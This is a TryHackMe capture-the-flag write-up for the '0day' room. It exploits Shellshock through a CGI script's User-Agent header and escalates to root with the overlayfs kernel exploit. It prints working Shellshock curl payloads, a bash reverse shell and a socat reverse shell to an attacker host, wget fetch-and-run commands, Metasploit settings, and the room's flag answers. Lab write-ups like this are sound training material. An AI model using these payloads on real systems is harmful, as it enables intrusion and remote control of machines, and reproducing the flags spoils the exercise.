---
tags:
  - CTF
  - TryHackMe
  - writeup
  - 57-Ubuntu
  - cgi
  - cve-2014-6271
  - cve-2015-1328
  - kernel-exploit
  - overlayfs
  - privesc
  - shellshock
  - web
  - shellshock-(cve-2014-6271)
  - kernel-exploit-(cve-2015-1328)
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{Sh3llSh0ck_r0ckz}
  user: THM{Sh3llSh0ck_r0ckz}
  root: THM{g00d_j0b_0day_is_Pleased}
---

# 0day — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** Shellshock (CVE-2014-6271) / Kernel Exploit (CVE-2015-1328)
- **Link:** https://tryhackme.com/r/room/0day

---

## Summary

A box running an outdated Ubuntu 14.04 system with Apache serving a CGI script vulnerable to Shellshock (CVE-2014-6271). Nikto identifies `/cgi-bin/test.cgi` as vulnerable. Exploitation is via injecting commands through the User-Agent header in HTTP requests to the CGI endpoint, yielding a shell as `www-data`. Privilege escalation uses the overlayfs local privilege escalation (CVE-2015-1328) targeting kernel 3.13.0 on Ubuntu 14.04. Both vulnerabilities are historically significant and the room is themed around the dangers of running unpatched systems.

---

## Flags

| Question | Answer |
|----------|--------|
| User Flag | `THM{Sh3llSh0ck_r0ckz}` |
| Root Flag | `THM{g00d_j0b_0day_is_Pleased}` |

---

## Enumeration

### Port Scan

```
22/tcp  open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13
80/tcp  open  http    Apache httpd 2.4.10 ((Ubuntu))
```

### Web App Surface

The site is 0day (Ryan Montgomery)'s personal page. Source code review and directory bruteforcing reveal several paths:

```
/cgi-bin/test.cgi  — CGI script, returns "Hello World" (Shellshock target)
/backup/           — contains an RSA private key (rabbit hole, uncrackable)
/secret/           — turtle image (steganography rabbit hole)
/img/              — static assets
```

### Nikto Scan

```bash
nikto --url http://<TARGET_IP>
```

Key finding:
```
OSVDB-112004: /cgi-bin/test.cgi: Site appears vulnerable to the 'shellshock' vulnerability
(http://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271)
```

> [!note] Nikto vs Gobuster
> Gobuster finds the directories, but Nikto is what flags the Shellshock vulnerability specifically. This room reinforces always running both a directory brute-forcer and a vulnerability scanner during enumeration.

---

## Exploitation -- Shellshock (CVE-2014-6271)

### Background

Shellshock is a vulnerability in Bash (versions through 4.3) where environment variables containing function definitions are not properly sanitized. When a CGI script is invoked, HTTP headers (like User-Agent) are passed as environment variables. By injecting a function definition followed by arbitrary commands, the CGI process executes those commands.

### Confirming RCE

```bash
curl -A "() { :;}; echo Content-Type: text/html; echo; /usr/bin/whoami;" \
  http://<TARGET_IP>/cgi-bin/test.cgi
# www-data
```

### Payload Anatomy

The User-Agent payload has four parts:

1. **`() { :;};`** -- empty function definition that triggers the vulnerability
2. **`echo Content-Type: text/html;`** -- prevents a 500 error by providing a valid HTTP Content-Type header
3. **`echo;`** -- blank line separating headers from body (required by HTTP spec)
4. **`/usr/bin/whoami;`** -- the actual command to execute

### Reverse Shell -- Manual Method

**Option A: wget + bash script**

Create `rs.sh` on attacker:
```bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

Download and execute via Shellshock:
```bash
# Download
curl -A "() { :;}; echo Content-Type: text/html; echo; /usr/bin/wget http://<ATTACKER_IP>/rs.sh -q -O /tmp/rs.sh" \
  http://<TARGET_IP>/cgi-bin/test.cgi

# Execute (with listener running)
curl -A "() { :;}; echo Content-Type: text/html; echo; /bin/bash /tmp/rs.sh" \
  http://<TARGET_IP>/cgi-bin/test.cgi
```

**Option B: socat for a full TTY**

Download a static socat binary, then:
```bash
# Download socat and make executable
curl -A "() { :;}; echo Content-Type: text/html; echo; /usr/bin/wget http://<ATTACKER_IP>/socat -q -O /tmp/socat; /bin/chmod +x /tmp/socat" \
  http://<TARGET_IP>/cgi-bin/test.cgi

# Connect back with full PTY
curl -A "() { :;}; echo Content-Type: text/html; echo; /tmp/socat tcp:<ATTACKER_IP>:53 exec:'bash -li',pty,stderr,sigint,setsid,sane" \
  http://<TARGET_IP>/cgi-bin/test.cgi
```

Listener:
```bash
sudo socat tcp-l:53 file:`tty`,raw,echo=0
```

### Reverse Shell -- Metasploit Method

```
use exploit/multi/http/apache_mod_cgi_bash_env_exec
set RHOSTS <TARGET_IP>
set TARGETURI /cgi-bin/test.cgi
set LHOST <ATTACKER_IP>
run
```

### User Flag

```bash
cat /home/ryan/user.txt
# THM{Sh3llSh0ck_r0ckz}
```

---

## Privilege Escalation -- overlayfs (CVE-2015-1328)

### System Fingerprinting

```bash
uname -a
# Linux ubuntu 3.13.0-32-generic #57-Ubuntu SMP Tue Jul 15 03:51:08 UTC 2014 x86_64

cat /etc/*-release
# Ubuntu 14.04.1 LTS

which gcc && gcc --version
# gcc 4.8.4 (installed on target)
```

Ubuntu 14.04 with kernel 3.13.0 -- ancient and vulnerable to multiple kernel exploits.

### Exploit Selection

```bash
searchsploit Ubuntu 14.04 3.13 Local Privilege Escalation
```

Target exploit:
```
Linux Kernel 3.13.0 < 3.19 (Ubuntu 12.04/14.04/14.10/15.04) - 'overlayfs' Local Privilege Escalation
EDB-ID: 37292
```

### Compilation and Execution

On attacker:
```bash
searchsploit -m 37292
dos2unix 37292.c
python3 -m http.server 80
```

On target:
```bash
wget http://<ATTACKER_IP>/37292.c -O /tmp/37292.c
cd /tmp
gcc 37292.c -o exploit
```

> [!warning] PATH Issue on This Box
> The default `$PATH` on this Ubuntu install is broken -- `gcc` can't find `cc1`. Fix it before compiling:
> ```bash
> export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
> ```
> Then `gcc` works normally. This is a common gotcha on old Ubuntu VMs.

```bash
./exploit
whoami
# root
```

### Root Flag

```bash
cat /root/root.txt
# THM{g00d_j0b_0day_is_Pleased}
```

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| RSA key in `/backup/` | Key is present but passphrase-protected and uncrackable with standard wordlists |
| Steganography on turtle image in `/secret/` | No embedded data found via zsteg/steghide |
| SSH with discovered usernames | No valid credentials, and room description hint is a misdirect |
| Subresource Integrity analysis | Interesting observation but not exploitable |

---

## Bad Habits This Room Catches

> [!danger] **Run Nikto — Not Just Gobuster — Against Web Servers**
> Gobuster finds directories. Nikto finds *vulnerabilities*. On this box, gobuster finds `/cgi-bin/` but doesn't test it for Shellshock. Nikto specifically tests CGI scripts against CVE-2014-6271 and flags it. The two tools answer different questions: "what paths exist?" vs "what's vulnerable?" Both are required in initial enumeration.

> [!danger] **Fix $PATH Before Compiling Kernel Exploits on Old Systems**
> The `gcc` on this Ubuntu 14.04 box can't find `cc1` because the default PATH is broken. If you don't `export PATH=...` first, compilation fails with a cryptic error and you might assume the exploit doesn't work. This is a common gotcha on old VMs that wastes time if you don't recognize it.

---

## Don't Walk Into This

> [!warning] **Chasing the RSA Key in /backup/ or the Image in /secret/**
> The `/backup/` directory contains a passphrase-protected RSA key that doesn't crack with rockyou. The `/secret/` directory has a turtle image with no hidden data. Both are deliberate rabbit holes. The instinct is "private key = SSH access" or "image = steganography." But the Shellshock CGI vulnerability is the intended entry — a server-side vuln, not a credential-based one. When Nikto flags a specific CVE, pursue that before chasing keys and images.

---

## Key Lessons

> [!tip] Always Run Nikto
> Gobuster finds directories, but Nikto specifically tests for known vulnerabilities like Shellshock against CGI endpoints. The two tools complement each other and should both be part of initial enumeration.

> [!tip] Shellshock Payload Structure
> The payload requires: function definition `() { :;};` to trigger the bug, then `echo Content-Type: text/html; echo;` to prevent a 500 error, then your actual commands. Without the Content-Type header and blank line, the server crashes instead of returning output.

> [!tip] Kernel Exploits as Last Resort
> This room's intended path is a kernel exploit, but in real engagements, kernel exploits risk crashing the target. Always exhaust sudo misconfigs, SUID binaries, cron jobs, and service misconfigs before reaching for kernel exploits. When you do use them, review the source code first.

> [!tip] Fix $PATH Before Compiling
> Old Ubuntu boxes sometimes have broken PATH variables that prevent `gcc` from finding `cc1`. If compilation fails with `execvp: No such file or directory`, export a standard PATH before retrying.

> [!tip] CVE-2014-6271 and CVE-2015-1328
> Both vulnerabilities in this room are historically significant. Shellshock (2014) affected millions of systems running Bash behind CGI. The overlayfs exploit (2015) affected default Ubuntu kernel configurations. Knowing these by CVE number is useful for cert exams and interviews.

---


---

## Lessons Learned

**Rabbit holes are part of the process** — documenting what didn't work is as valuable as what did.

**Known CVE exploitation** — CVE-2014-6271, CVE-2015-1328 demonstrates the importance of patching known vulnerabilities promptly.

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

**SSH key hygiene** — private keys with weak permissions or left in accessible locations enable lateral movement.

## Tools Used

- `nmap`, `nikto`, `gobuster`/`dirsearch`
- `curl` (manual Shellshock exploitation)
- `socat` (stable reverse shell)
- Metasploit `apache_mod_cgi_bash_env_exec` (alternative)
- `searchsploit` (EDB-37292, overlayfs)
- `gcc` (on-target kernel exploit compilation)

---

## Tags

#ctf #thm #tryhackme #shellshock #cve-2014-6271 #kernel-exploit #cve-2015-1328 #overlayfs #cgi #web #privesc

---

*TryHackMe — 0day | Pwned*
